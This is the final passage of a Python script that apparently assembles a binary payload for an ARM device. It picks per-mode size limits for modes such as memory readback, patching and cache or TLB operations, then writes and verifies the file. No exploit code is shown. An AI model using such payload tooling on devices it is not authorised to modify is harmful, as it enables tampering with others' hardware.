             0x40 if args.mode in ("patchcpy29m", "readback2", "iciflash", "tlbiis", "cpsr", "dcimvac", "mrcbyte", "mrcbyte3") else
             0x68 if args.mode == "patchcpy3" else
             0x58 if args.mode in ("marker", "patchfix6", "patchrd", "patchrd2", "patchrd3", "patchcpy", "patchcpy2") else
             0x40 if args.mode in ("callusb", "calllog") else
             0x40)
    assert len(payload) <= limit, f"payload {len(payload)} too big"
    open(out, "wb").write(payload)
    print("wrote", out, len(payload), "verify", "OK" if ok else "FAILED")


if __name__ == "__main__":
    main()
